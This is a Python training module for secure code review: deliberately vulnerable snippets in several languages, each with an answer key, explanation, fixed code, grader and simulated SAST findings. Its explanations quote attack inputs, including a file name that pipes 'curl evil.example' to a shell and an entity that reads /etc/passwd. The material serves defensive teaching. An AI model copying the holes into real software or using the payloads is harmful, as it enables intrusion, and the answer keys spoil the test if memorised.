"""AppSec - secure code review (SAST by hand) and SAST tool triage.

Each snippet: the code, the vulnerable line(s), the class, three possible fixes (one right), the explanation and the fixed code.
Some snippets are SAFE on purpose - spotting a false alarm is part of the job."""
import random

CLASSES = ["SQL injection", "Cross-site scripting (XSS)", "OS command injection", "Path traversal", "Server-side request forgery (SSRF)",
           "Broken access control / IDOR", "Hard-coded secret", "Weak password hashing", "Insecure deserialization", "Open redirect",
           "Missing CSRF protection", "Weak session handling", "XML external entities (XXE)", "Sensitive data in logs", "No vulnerability"]
OWASP = {"SQL injection": "A03 Injection", "Cross-site scripting (XSS)": "A03 Injection", "OS command injection": "A03 Injection",
         "Path traversal": "A01 Broken Access Control", "Server-side request forgery (SSRF)": "A10 SSRF", "Broken access control / IDOR": "A01 Broken Access Control",
         "Hard-coded secret": "A07 Identification & Authentication Failures", "Weak password hashing": "A02 Cryptographic Failures",
         "Insecure deserialization": "A08 Software & Data Integrity Failures", "Open redirect": "A01 Broken Access Control",
         "Missing CSRF protection": "A01 Broken Access Control", "Weak session handling": "A07 Identification & Authentication Failures",
         "XML external entities (XXE)": "A05 Security Misconfiguration", "Sensitive data in logs": "A09 Security Logging & Monitoring Failures",
         "No vulnerability": "-"}
SNIPPETS = []


def R(sid, level, title, lang, code, lines, cls, fixes, explain, secure, cwe):
    SNIPPETS.append({"id": sid, "level": level, "title": title, "lang": lang, "code": code.strip("\n"), "lines": lines, "cls": cls, "fixes": fixes,
                     "explain": explain, "secure": secure.strip("\n"), "cwe": cwe, "owasp": OWASP[cls]})


R("py_sqli_login", 1, "Login check", "python", '''
@app.route("/login", methods=["POST"])
def login():
    user = request.form["username"]
    pw = request.form["password"]
    sql = f"SELECT id FROM users WHERE name = '{user}' AND pw_hash = '{hash_pw(pw)}'"
    row = db.execute(sql).fetchone()
    if row:
        session["uid"] = row[0]
        return redirect("/home")
    return "Bad login", 401''', [5], "SQL injection",
  [("Use a parameterized query: db.execute(\"... WHERE name = ? AND pw_hash = ?\", (user, hash_pw(pw)))", True),
   ("Strip single quotes from user with user.replace(\"'\", \"\")", False), ("Limit the username to 20 characters", False)],
  "The username goes straight into the SQL text, so  admin'--  ends the string and comments out the password check.",
  '''sql = "SELECT id FROM users WHERE name = ? AND pw_hash = ?"
row = db.execute(sql, (user, hash_pw(pw))).fetchone()''', "CWE-89")

R("php_xss_search", 1, "Search results page", "php", '''
<?php
$q = $_GET['q'] ?? '';
$results = search_products($q);
?>
<h2>Results for: <?php echo $q; ?></h2>
<ul>
<?php foreach ($results as $r): ?>
  <li><?php echo htmlspecialchars($r['name']); ?></li>
<?php endforeach; ?>
</ul>''', [5], "Cross-site scripting (XSS)",
  [("Output-encode it: echo htmlspecialchars($q, ENT_QUOTES, 'UTF-8');", True), ("Remove the word <script> from $q", False),
   ("Make the search form use POST instead of GET", False)],
  "$q is echoed into HTML without encoding. Line 8 does it right for product names; line 5 forgot.",
  '''<h2>Results for: <?php echo htmlspecialchars($q, ENT_QUOTES, 'UTF-8'); ?></h2>''', "CWE-79")

R("node_cmdi_ping", 2, "Network check endpoint", "javascript", '''
const { exec } = require("child_process");

app.get("/ping", (req, res) => {
  const host = req.query.host;
  exec(`ping -c 1 ${host}`, (err, stdout) => {
    res.type("text/plain").send(stdout || String(err));
  });
});''', [5], "OS command injection",
  [("Validate host as an IP/hostname with a strict allowlist regex and call execFile('ping', ['-c', '1', host]) - no shell", True),
   ("Block the ; character", False), ("Run the server as a normal user instead of root", False)],
  "exec() runs the string through a shell, so  127.0.0.1; cat /etc/passwd  runs a second command. Blocking one character never covers |, &&, $(), newlines...",
  '''const { execFile } = require("child_process");
if (!/^[a-zA-Z0-9.-]{1,253}$/.test(host)) return res.status(400).send("bad host");
execFile("ping", ["-c", "1", host], (err, stdout) => res.type("text/plain").send(stdout));''', "CWE-78")

R("py_traversal", 2, "Invoice download", "python", '''
FILES = "/srv/portal/invoices"

@app.route("/invoice")
def invoice():
    name = request.args.get("file", "")
    path = os.path.join(FILES, name)
    return send_file(path)''', [6, 7], "Path traversal",
  [("Resolve the real path and check it's still inside FILES (or look the name up in the user's own invoice list)", True),
   ("Replace '../' with '' in name", False), ("Only allow names that end in .pdf", False)],
  "os.path.join with  ../../etc/passwd  walks out of the folder. (And if name is absolute, join throws FILES away entirely.) Stripping ../ once is bypassed by ....//",
  '''path = os.path.realpath(os.path.join(FILES, name))
if not path.startswith(os.path.realpath(FILES) + os.sep):
    abort(404)
return send_file(path)''', "CWE-22")

R("java_idor", 2, "Get account details", "java", '''
@GetMapping("/api/accounts/{id}")
public Account getAccount(@PathVariable long id, Principal principal) {
    Account acct = accountRepo.findById(id).orElseThrow();
    return acct;
}''', [3, 4], "Broken access control / IDOR",
  [("Check ownership: if (!acct.getOwner().equals(principal.getName())) throw new AccessDeniedException(...)", True),
   ("Use UUIDs instead of numbers for ids", False), ("Require HTTPS", False)],
  "Any logged-in user can read ANY account by changing the id. Unguessable ids only hide the problem; the server must check ownership.",
  '''Account acct = accountRepo.findById(id).orElseThrow();
if (!acct.getOwner().equals(principal.getName())) throw new AccessDeniedException("not yours");
return acct;''', "CWE-639")

R("py_secret", 1, "Payment API client", "python", '''
import requests

API_KEY = "sk_live_51Hx9QeL2pT7vWb3RkY8"

def charge(customer_id, cents):
    return requests.post("https://api.payments.example/charge",
                         headers={"Authorization": f"Bearer {API_KEY}"},
                         json={"customer": customer_id, "amount": cents}, timeout=10)''', [3], "Hard-coded secret",
  [("Load it from a secrets manager or environment variable (os.environ['PAYMENTS_KEY']) and rotate the leaked key", True),
   ("Base64-encode the key in the source", False), ("Move it to the bottom of the file", False)],
  "A live key in source code ends up in git history, backups and every developer laptop. Treat it as leaked: rotate it.",
  '''API_KEY = os.environ["PAYMENTS_KEY"]   # injected at deploy time from the secrets manager''', "CWE-798")

R("php_md5", 2, "Store a new password", "php", '''
function create_user($db, $name, $password) {
    $hash = md5($password);
    $stmt = $db->prepare("INSERT INTO users (name, pw) VALUES (?, ?)");
    $stmt->execute([$name, $hash]);
}''', [2], "Weak password hashing",
  [("Use password_hash($password, PASSWORD_DEFAULT) and password_verify() on login", True), ("Use sha1() instead", False),
   ("Hash it twice: md5(md5($password))", False)],
  "MD5 is fast and unsalted: leaked hashes crack in seconds with GPUs and rainbow tables. Passwords need a slow, salted algorithm (bcrypt/argon2).",
  '''$hash = password_hash($password, PASSWORD_DEFAULT);   // bcrypt/argon2, salted''', "CWE-916")

R("py_pickle", 3, "Remember-me cookie", "python", '''
import base64, pickle

@app.route("/")
def home():
    raw = request.cookies.get("prefs")
    prefs = pickle.loads(base64.b64decode(raw)) if raw else {}
    return render_template("home.html", prefs=prefs)''', [6], "Insecure deserialization",
  [("Store prefs as JSON (json.loads) - and sign the cookie - never unpickle data a user controls", True),
   ("Check the cookie is valid Base64 first", False), ("Wrap it in try/except", False)],
  "pickle.loads can run code chosen by whoever built the data. A crafted cookie = remote code execution.",
  '''prefs = json.loads(signer.unsign(raw)) if raw else {}   # JSON + itsdangerous signature''', "CWE-502")

R("node_redirect", 2, "After-login redirect", "javascript", '''
app.post("/login", async (req, res) => {
  const ok = await checkPassword(req.body.user, req.body.pass);
  if (!ok) return res.status(401).send("bad login");
  req.session.user = req.body.user;
  res.redirect(req.query.next || "/");
});''', [5], "Open redirect",
  [("Only allow relative paths: if next starts with '/' and not '//', use it; otherwise go to '/'", True),
   ("URL-encode next", False), ("Check that next contains our domain name", False)],
  "A phishing link like /login?next=https://evil.example sends users to the attacker right after a real login. 'Contains our domain' is beaten by ourdomain.evil.example.",
  '''const next = req.query.next || "/";
res.redirect(next.startsWith("/") && !next.startsWith("//") ? next : "/");''', "CWE-601")

R("py_ssrf", 3, "Import a profile picture from a URL", "python", '''
@app.route("/avatar", methods=["POST"])
def avatar():
    url = request.form["url"]
    data = requests.get(url, timeout=5).content
    save_avatar(current_user.id, data)
    return "ok"''', [4], "Server-side request forgery (SSRF)",
  [("Allowlist the hosts you'll fetch from, resolve the address and refuse private/link-local ranges (169.254.x.x, 10.x...), no redirects", True),
   ("Block the string 'localhost'", False), ("Only allow URLs that end in .png", False)],
  "The server will fetch ANY URL - including http://169.254.169.254/ (cloud credentials) and internal admin pages. Blocklists of strings are bypassed by other spellings of the same address.",
  '''u = urlparse(url)
if u.scheme != "https" or u.hostname not in ALLOWED_IMAGE_HOSTS: abort(400)
data = requests.get(url, timeout=5, allow_redirects=False).content''', "CWE-918")

R("java_xxe", 4, "Parse an uploaded XML invoice", "java", '''
public Invoice parse(InputStream xml) throws Exception {
    DocumentBuilderFactory f = DocumentBuilderFactory.newInstance();
    DocumentBuilder b = f.newDocumentBuilder();
    Document doc = b.parse(xml);
    return Invoice.from(doc);
}''', [2, 3], "XML external entities (XXE)",
  [("Disable DTDs/external entities: f.setFeature(\"http://apache.org/xml/features/disallow-doctype-decl\", true)", True),
   ("Check the file ends in .xml", False), ("Limit the upload to 1 MB", False)],
  "Default XML parsers resolve external entities, so <!ENTITY x SYSTEM \"file:///etc/passwd\"> reads server files (or makes SSRF requests).",
  '''DocumentBuilderFactory f = DocumentBuilderFactory.newInstance();
f.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
f.setXIncludeAware(false); f.setExpandEntityReferences(false);''', "CWE-611")

R("py_log", 2, "Login logging", "python", '''
def login(username, password):
    log.info(f"login attempt user={username} password={password}")
    user = users.get(username)
    if user and verify(password, user.pw_hash):
        log.info(f"login ok user={username}")
        return True
    log.warning(f"login failed user={username}")
    return False''', [2], "Sensitive data in logs",
  [("Never log passwords (or tokens): log the username, result and source IP only", True), ("Lower the log level to debug", False),
   ("Hash the log file", False)],
  "Every password typed - including real ones mistyped into the username field - ends up in log files that many people can read.",
  '''log.info(f"login attempt user={username} ip={request.remote_addr}")''', "CWE-532")

R("php_csrf", 3, "Change email form handler", "php", '''
session_start();
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $uid = $_SESSION['uid'];
    $email = $_POST['email'];
    $db->prepare("UPDATE users SET email = ? WHERE id = ?")->execute([$email, $uid]);
    echo "Email updated";
}''', [2], "Missing CSRF protection",
  [("Require a per-session CSRF token in the form and compare it with hash_equals() (plus SameSite cookies)", True),
   ("Check the Referer header contains our domain", False), ("Use a prepared statement", False)],
  "Any website the user visits can auto-submit this form; the browser attaches the session cookie. Changing the email = account takeover via password reset.",
  '''if (!hash_equals($_SESSION['csrf'], $_POST['csrf'] ?? '')) { http_response_code(403); exit; }''', "CWE-352")

R("node_session", 3, "Create a session ID", "javascript", '''
let counter = 1000;
function newSessionId(username) {
  counter += 1;
  return Buffer.from(`${username}:${counter}`).toString("base64");
}''', [3, 4], "Weak session handling",
  [("Use a cryptographically random ID: crypto.randomBytes(32).toString('hex')", True), ("Use SHA-256 of the username instead", False),
   ("Start the counter at a bigger number", False)],
  "Base64 isn't secret: anyone can decode their own ID, see username:counter, and build a valid ID for another user.",
  '''const crypto = require("crypto");
function newSessionId() { return crypto.randomBytes(32).toString("hex"); }''', "CWE-330")

R("py_safe_query", 1, "Product lookup", "python", '''
@app.route("/product/<int:pid>")
def product(pid):
    row = db.execute("SELECT name, price FROM products WHERE id = ?", (pid,)).fetchone()
    if not row:
        abort(404)
    return render_template("product.html", name=row[0], price=row[1])''', [], "No vulnerability",
  [("Nothing to fix - it's parameterized, typed (<int:pid>) and the template auto-escapes", True), ("Escape quotes in pid", False),
   ("Switch to an ORM", False)],
  "A SAST tool might flag 'SQL built in a request handler', but the query is parameterized and pid is forced to an int. This is a false positive.",
  '''(already secure)''', "-")

R("php_safe_output", 1, "Comment list", "php", '''
<?php foreach ($comments as $c): ?>
  <div class="comment">
    <b><?= htmlspecialchars($c['author'], ENT_QUOTES, 'UTF-8') ?></b>
    <p><?= htmlspecialchars($c['body'], ENT_QUOTES, 'UTF-8') ?></p>
  </div>
<?php endforeach; ?>''', [], "No vulnerability",
  [("Nothing to fix - every value is output-encoded for HTML", True), ("Strip <script> tags before saving", False), ("Store comments in a separate database", False)],
  "Both values are encoded at output time with the right context and charset. A scanner flagging 'user data echoed' here is a false positive.",
  '''(already secure)''', "-")

R("java_sqli_order", 3, "Sortable report", "java", '''
public List<Row> report(String sortColumn) {
    String sql = "SELECT name, total FROM sales ORDER BY " + sortColumn;
    return jdbc.query(sql, rowMapper);
}''', [2], "SQL injection",
  [("Map the input to an allowlist of real column names (switch / Map) - ORDER BY can't take a ? parameter", True),
   ("Use PreparedStatement with ORDER BY ?", False), ("Escape single quotes in sortColumn", False)],
  "Column names can't be bound as parameters, so people concatenate - and the sort parameter becomes an injection point. Allowlisting is the fix.",
  '''String col = Map.of("name", "name", "total", "total").getOrDefault(sortColumn, "name");
String sql = "SELECT name, total FROM sales ORDER BY " + col;''', "CWE-89")

R("node_xss_dom", 3, "Show a welcome name from the URL", "javascript", '''
// runs in the browser
const params = new URLSearchParams(location.search);
const name = params.get("name") || "guest";
document.getElementById("welcome").innerHTML = "Hello, " + name + "!";''', [4], "Cross-site scripting (XSS)",
  [("Use textContent instead of innerHTML (or encode the value)", True), ("Use encodeURIComponent(name)", False), ("Limit name to 30 characters", False)],
  "DOM-based XSS: ?name=<img src=x onerror=alert(1)> is parsed as HTML. textContent treats it as plain text.",
  '''document.getElementById("welcome").textContent = "Hello, " + name + "!";''', "CWE-79")

R("py_admin", 2, "Delete a user (admin only)", "python", '''
@app.route("/admin/delete", methods=["POST"])
@login_required
def delete_user():
    if request.cookies.get("is_admin") == "1":
        users.delete(request.form["id"])
        return "deleted"
    return "forbidden", 403''', [4], "Broken access control / IDOR",
  [("Decide on the server from the logged-in user's role (current_user.is_admin), never from a client cookie", True),
   ("Sign the is_admin cookie with Base64", False), ("Hide the delete button from normal users", False)],
  "The client controls cookies. Anyone can add is_admin=1 in their browser or a proxy and delete users.",
  '''if not current_user.is_admin:
    abort(403)''', "CWE-565")

R("cs_safe_hash", 2, "Password storage", "csharp", '''
public string HashPassword(string password)
{
    return BCrypt.Net.BCrypt.HashPassword(password, workFactor: 12);
}

public bool Verify(string password, string hash)
{
    return BCrypt.Net.BCrypt.Verify(password, hash);
}''', [], "No vulnerability",
  [("Nothing to fix - bcrypt with a work factor of 12 is a good choice", True), ("Add MD5 before bcrypt", False), ("Use SHA-512 instead", False)],
  "bcrypt is slow and salted by design. A 'crypto usage' SAST rule may flag it, but this is the recommended approach.",
  '''(already secure)''', "-")

R("php_cmdi_convert", 3, "Convert an uploaded image", "php", '''
$name = $_FILES['img']['name'];
move_uploaded_file($_FILES['img']['tmp_name'], "/tmp/" . $name);
system("convert /tmp/" . $name . " -resize 200x200 /var/www/thumbs/" . $name);''', [3], "OS command injection",
  [("Never put user input in a shell string: generate your own file name and use escapeshellarg() (or an image library)", True),
   ("Check the extension is .jpg", False), ("Run convert with nice -n 10", False)],
  "The original file name comes from the attacker: x.jpg;curl evil.example|sh becomes a command. (Line 2 also lets them pick the path.)",
  '''$safe = bin2hex(random_bytes(8)) . ".jpg";
move_uploaded_file($_FILES['img']['tmp_name'], "/tmp/$safe");
system("convert " . escapeshellarg("/tmp/$safe") . " -resize 200x200 " . escapeshellarg("/var/www/thumbs/$safe"));''', "CWE-78")

R("node_jwt_none", 4, "Verify a JWT", "javascript", '''
function verifyToken(token) {
  const [h, p, s] = token.split(".");
  const header = JSON.parse(Buffer.from(h, "base64url"));
  if (header.alg === "none") return JSON.parse(Buffer.from(p, "base64url"));
  const good = crypto.createHmac("sha256", SECRET).update(h + "." + p).digest("base64url");
  return good === s ? JSON.parse(Buffer.from(p, "base64url")) : null;
}''', [4], "Weak session handling",
  [("Never trust the token's own alg: verify with a fixed algorithm (jwt.verify(token, SECRET, {algorithms: ['HS256']}))", True),
   ("Lowercase alg before comparing", False), ("Use a longer secret", False)],
  "The attacker picks the header. alg: none = no signature check = forge any user or role.",
  '''return jwt.verify(token, SECRET, { algorithms: ["HS256"] });''', "CWE-347")

R("py_safe_redirect", 2, "Logout redirect", "python", '''
SAFE = {"/", "/login", "/goodbye"}

@app.route("/logout")
def logout():
    session.clear()
    nxt = request.args.get("next", "/")
    return redirect(nxt if nxt in SAFE else "/")''', [], "No vulnerability",
  [("Nothing to fix - next must be one of three known paths", True), ("URL-encode next", False), ("Remove the next parameter", False)],
  "An allowlist of exact values is the strongest fix for redirects. A rule matching 'redirect(user input)' gives a false positive here.",
  '''(already secure)''', "-")

R("java_deser", 4, "Read a saved cart", "java", '''
public Cart loadCart(HttpServletRequest req) throws Exception {
    String b64 = req.getCookies()[0].getValue();
    ObjectInputStream in = new ObjectInputStream(
        new ByteArrayInputStream(Base64.getDecoder().decode(b64)));
    return (Cart) in.readObject();
}''', [3, 4, 5], "Insecure deserialization",
  [("Don't deserialize client data: store the cart server-side (or as signed JSON) and use an ObjectInputFilter allowlist if you must", True),
   ("Catch ClassCastException", False), ("Encrypt the cookie with Base64", False)],
  "Java native deserialization of attacker data can run gadget chains (think ysoserial) before the cast even happens.",
  '''Cart cart = cartRepo.findBySession(req.getSession().getId());''', "CWE-502")

BY_ID = {s["id"]: s for s in SNIPPETS}


def public(sid):
    s = BY_ID[sid]
    order = list(range(len(s["fixes"])))
    random.Random(sid).shuffle(order)
    return {"id": sid, "title": s["title"], "lang": s["lang"], "level": s["level"], "code": s["code"], "classes": CLASSES,
            "fixes": [s["fixes"][i][0] for i in order], "_order": order}


def grade(sid, lines, cls, fix_idx):
    s = BY_ID[sid]
    order = list(range(len(s["fixes"])))
    random.Random(sid).shuffle(order)
    good_fix = order.index(next(i for i, f in enumerate(s["fixes"]) if f[1]))
    lines = sorted(set(int(x) for x in lines or []))
    items = []
    if s["lines"]:
        hit = bool(set(lines) & set(s["lines"]))
        extra = [l for l in lines if l not in s["lines"]]
        pts = 40 if hit and not extra else 25 if hit else 0
        items.append(("Vulnerable line", pts, 40, "Right line." if pts == 40 else f"Close - the issue is on line {', '.join(map(str, s['lines']))}." if hit
                      else f"The issue is on line {', '.join(map(str, s['lines']))}."))
    else:
        pts = 40 if not lines else 0
        items.append(("Vulnerable line", pts, 40, "Right - there's no vulnerable line." if pts else "This code is safe - no line should be marked."))
    items.append(("Vulnerability class", 30 if cls == s["cls"] else 0, 30, "Correct." if cls == s["cls"] else f"It's: {s['cls']}."))
    items.append(("Fix", 30 if fix_idx == good_fix else 0, 30, "Correct." if fix_idx == good_fix else "See the right fix below."))
    score = sum(i[1] for i in items)
    return {"score": score, "items": items, "answer": {"lines": s["lines"], "cls": s["cls"], "fix": s["fixes"][order[good_fix]][0], "cwe": s["cwe"],
                                                         "owasp": s["owasp"]}, "explain": s["explain"], "secure": s["secure"], "passed": score >= 70}


# ---------------------------------------------------------------- SAST tool triage: a scanner's findings over several snippets
SAST_RULES = {
    "SQL injection": "python.flask.security.sql-string-concat / tainted SQL string",
    "Cross-site scripting (XSS)": "php.lang.security.echo-unescaped / tainted output",
    "OS command injection": "javascript.child-process.exec-tainted",
    "Path traversal": "python.flask.path-traversal-open",
    "Server-side request forgery (SSRF)": "python.requests.ssrf-tainted-url",
    "Broken access control / IDOR": "java.spring.missing-authorization-check",
    "Hard-coded secret": "generic.secrets.api-key",
    "Weak password hashing": "php.crypto.weak-hash-md5",
    "Insecure deserialization": "python.pickle.untrusted-loads",
    "Open redirect": "javascript.express.open-redirect",
    "Missing CSRF protection": "php.csrf.missing-token",
    "Weak session handling": "javascript.crypto.insecure-random-session",
    "XML external entities (XXE)": "java.xxe.documentbuilderfactory",
    "Sensitive data in logs": "python.logging.password-in-log",
}
FP_RULES = {"py_safe_query": ("SQL injection", 3), "php_safe_output": ("Cross-site scripting (XSS)", 4), "cs_safe_hash": ("Weak password hashing", 3),
            "py_safe_redirect": ("Open redirect", 7)}


EXT = {'python': 'py', 'php': 'php', 'javascript': 'js', 'java': 'java', 'csharp': 'cs'}


def sast_report(rng, n=6):
    vulns = [s for s in SNIPPETS if s["lines"]]
    picks = rng.sample(vulns, n - 2) + [BY_ID[k] for k in rng.sample(list(FP_RULES), 2)]
    rng.shuffle(picks)
    out = []
    for i, s in enumerate(picks, 1):
        if s["lines"]:
            out.append({"n": i, "snippet": s["id"], "file": f"{s['id'].split('_')[0]}/{s['id']}.{EXT[s['lang']]}",
                        "line": s["lines"][0], "rule": SAST_RULES[s["cls"]], "cls": s["cls"], "truth": True, "lang": s["lang"], "code": s["code"]})
        else:
            cls, line = FP_RULES[s["id"]]
            out.append({"n": i, "snippet": s["id"], "file": f"{s['id'].split('_')[0]}/{s['id']}.{EXT[s['lang']]}",
                        "line": line, "rule": SAST_RULES[cls], "cls": cls, "truth": False, "lang": s["lang"], "code": s["code"]})
    return out
